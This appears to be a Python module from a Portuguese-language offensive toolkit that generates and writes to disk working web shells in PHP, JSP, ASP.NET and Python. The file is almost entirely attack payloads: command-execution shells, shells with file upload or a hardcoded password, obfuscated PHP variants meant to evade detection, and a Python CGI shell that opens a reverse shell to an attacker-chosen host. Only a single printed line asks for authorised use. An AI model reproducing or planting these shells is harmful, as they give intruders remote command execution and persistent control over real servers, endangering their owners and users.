import os
import subprocess
import json
from modules.utils import create_domain_structure
from datetime import datetime

with open("config.json", "r") as f:
    config = json.load(f)

SEC_LISTS_PATH = config["seclists_path"]
OUTPUT_DIR = config["output_directory"]

def generate_php_shells():
    """Gera web shells em PHP"""
    basic = [
        """<?php system($_GET['cmd']); ?>""",
        
        """<?php echo shell_exec($_GET['cmd']); ?>""",
        
        """<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>"""
    ]
    
    advanced = [
        """<?php
if (isset($_REQUEST['upload'])) {
    file_put_contents($_REQUEST['upload'], file_get_contents("php://input"));
} elseif (isset($_REQUEST['cmd'])) {
    echo "<pre>".shell_exec($_REQUEST['cmd'])."</pre>";
}
?>""",

        """<?php
session_start();
if (isset($_REQUEST['pass'])) {
    $_SESSION['pass'] = $_REQUEST['pass'];
}
if (isset($_SESSION['pass']) && $_SESSION['pass'] === "secret") {
    if (isset($_REQUEST['cmd'])) {
        echo "<pre>".shell_exec($_REQUEST['cmd'])."</pre>";
    }
} else {
    echo "Access Denied";
}
?>"""
    ]
    
    obfuscated = [
        """<?php $x=str_rot13('flfgrz');$x($_GET['cmd']);?>""",
        
        """<?=$_="";$_="'";$_=($_^"<").($_^">;").($_^"/");${'_'.$_}["_"](${'_'.$_}["__"]);?>""",
        
        """<?php
$func = base64_decode("c3lzdGVt");
$cmd = $_GET['cmd'];
$func($cmd);
?>"""
    ]
    
    return {
        "basic": basic,
        "advanced": advanced,
        "obfuscated": obfuscated
    }

def generate_jsp_shells():
    """Gera web shells em JSP"""
    basic = [
        """<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>""",
        
        """<%
Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
java.io.InputStream in = p.getInputStream();
int c;
while ((c = in.read()) != -1) {
    out.print((char)c);
}
%>"""
    ]
    
    advanced = [
        """<%@page import="java.lang.*"%>
<%@page import="java.util.*"%>
<%@page import="java.io.*"%>
<%@page import="java.net.*"%>
<%
String cmd = request.getParameter("cmd");
String output = "";
if(cmd != null) {
    String s = null;
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));
    while((s = sI.readLine()) != null) { output += s+"\\n"; }
}
%>
<pre><%=output %></pre>""",

        """<%@page import="java.io.*,java.util.*,java.net.*,java.sql.*,java.text.*"%>
<%!
static String cs(String str) throws Exception {
    return new String(str.getBytes("ISO-8859-1"), "UTF-8");
}
%>
<%
String cmd = request.getParameter("cmd");
String output = "";
if(cmd != null) {
    String[] c = {"/bin/sh", "-c", cmd};
    Process p = Runtime.getRuntime().exec(c);
    BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String s = "";
    while((s = sI.readLine()) != null) { output += s+"\\n"; }
}
%>
<pre><%=output %></pre>"""
    ]
    
    return {
        "basic": basic,
        "advanced": advanced
    }

def generate_aspx_shells():
    """Gera web shells em ASP.NET"""
    basic = [
        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<% Process.Start(Request["cmd"]); %>""",

        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
ProcessStartInfo psi = new ProcessStartInfo();
psi.FileName = "cmd.exe";
psi.Arguments = "/c " + Request["cmd"];
psi.RedirectStandardOutput = true;
psi.UseShellExecute = false;
Process p = Process.Start(psi);
Response.Write(p.StandardOutput.ReadToEnd());
%>"""
    ]
    
    advanced = [
        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
    if (Request["cmd"] != null) {
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + Request["cmd"];
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        psi.UseShellExecute = false;
        Process p = Process.Start(psi);
        string output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
        Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
    }
}
</script>""",

        """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Net" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
    if (Request.Files.Count > 0) {
        HttpPostedFile file = Request.Files[0];
        string fileName = Path.GetFileName(file.FileName);
        string savePath = Server.MapPath("~/") + fileName;
        file.SaveAs(savePath);
        Response.Write("File uploaded: " + fileName);
    }
    if (Request["cmd"] != null) {
        ProcessStartInfo psi = new ProcessStartInfo();
        psi.FileName = "cmd.exe";
        psi.Arguments = "/c " + Request["cmd"];
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        Process p = Process.Start(psi);
        Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
    }
}
</script>
<form method="post" enctype="multipart/form-data">
<input type="file" name="file" />
<input type="submit" value="Upload" />
</form>"""
    ]
    
    return {
        "basic": basic,
        "advanced": advanced
    }

def generate_python_shells():
    """Gera web shells em Python"""
    basic = [
        """import os
import cgi
print("Content-type: text/html\\n")
form = cgi.FieldStorage()
if "cmd" in form:
    os.system(form["cmd"].value)""",

        """#!/usr/bin/env python
import subprocess
import cgi
print("Content-type: text/html\\n")
form = cgi.FieldStorage()
if "cmd" in form:
    output = subprocess.check_output(form["cmd"].value, shell=True)
    print(output.decode())"""
    ]
    
    advanced = [
        """#!/usr/bin/env python3
import cgi
import subprocess
import base64

print("Content-type: text/html\\n")

form = cgi.FieldStorage()
if "cmd" in form:
    cmd = base64.b64decode(form["cmd"].value).decode()
    try:
        output = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
        print("<pre>" + output.decode() + "</pre>")
    except subprocess.CalledProcessError as e:
        print("<pre>Error: " + str(e.output.decode()) + "</pre>")""",

        """#!/usr/bin/env python3
import os
import cgi
import subprocess
import base64
import socket

def reverse_shell(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, int(port)))
    os.dup2(s.fileno(),0)
    os.dup2(s.fileno(),1)
    os.dup2(s.fileno(),2)
    p = subprocess.call(["/bin/sh","-i"])

print("Content-type: text/html\\n")
form = cgi.FieldStorage()

if "connect" in form:
    host, port = form["connect"].value.split(":")
    reverse_shell(host, port)
elif "cmd" in form:
    cmd = base64.b64decode(form["cmd"].value).decode()
    output = subprocess.check_output(cmd, shell=True)
    print("<pre>" + output.decode() + "</pre>")"""
    ]
    
    return {
        "basic": basic,
        "advanced": advanced
    }

def save_shells(shell_type, shells):
    """Salva as web shells em arquivos"""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    base_dir = os.path.join("results", "web_shells", shell_type)
    os.makedirs(base_dir, exist_ok=True)
    
    for category, shell_list in shells.items():
        for i, shell in enumerate(shell_list, 1):
            filename = f"{category}_shell_{i}.{shell_type}"
            filepath = os.path.join(base_dir, filename)
            
            with open(filepath, "w", encoding="utf-8") as f:
                f.write(f"# {shell_type.upper()} Web Shell - {category.title()} Version {i}\n")
                f.write(f"# Generated at: {timestamp}\n")
                f.write(f"# Usage: Depends on the shell type, usually via ?cmd=command\n\n")
                f.write(shell)
            
            print(f"✅ {category.title()} shell {i} salva em: {filepath}")

def run():
    """Função principal que executa o módulo de geração de web shells"""
    print("\n🔨 Gerador de Web Shells")
    print("=" * 50)
    print("\n📝 Este módulo gera diferentes tipos de web shells.")
    print("   As shells serão salvas em results/web_shells/ para uso posterior.\n")
    
    shell_types = {
        "1": ("PHP Web Shells", "php", generate_php_shells),
        "2": ("JSP Web Shells", "jsp", generate_jsp_shells),
        "3": ("ASP.NET Web Shells", "aspx", generate_aspx_shells),
        "4": ("Python Web Shells", "py", generate_python_shells)
    }
    
    print("🔨 Tipos de Web Shells Disponíveis:")
    for key, (name, _, _) in shell_types.items():
        print(f"{key}. {name}")
    print("0. Voltar ao menu principal\n")
    
    try:
        option = input("Escolha uma opção (0-4): ").strip()
        
        if option == "0":
            return
            
        if option not in shell_types:
            print("❌ Opção inválida!")
            return
            
        name, ext, generator = shell_types[option]
        print(f"\n📝 Gerando {name}...")
        
        shells = generator()
        save_shells(ext, shells)
        
        print(f"\n✅ Todas as shells foram geradas e salvas em: results/web_shells/{ext}/")
        print("\n⚠️ AVISO: Use estas shells apenas em ambientes autorizados!")
        
    except KeyboardInterrupt:
        print("\n\n⚠️ Operação cancelada pelo usuário.")
    except Exception as e:
        print(f"\n❌ Erro: {str(e)}")
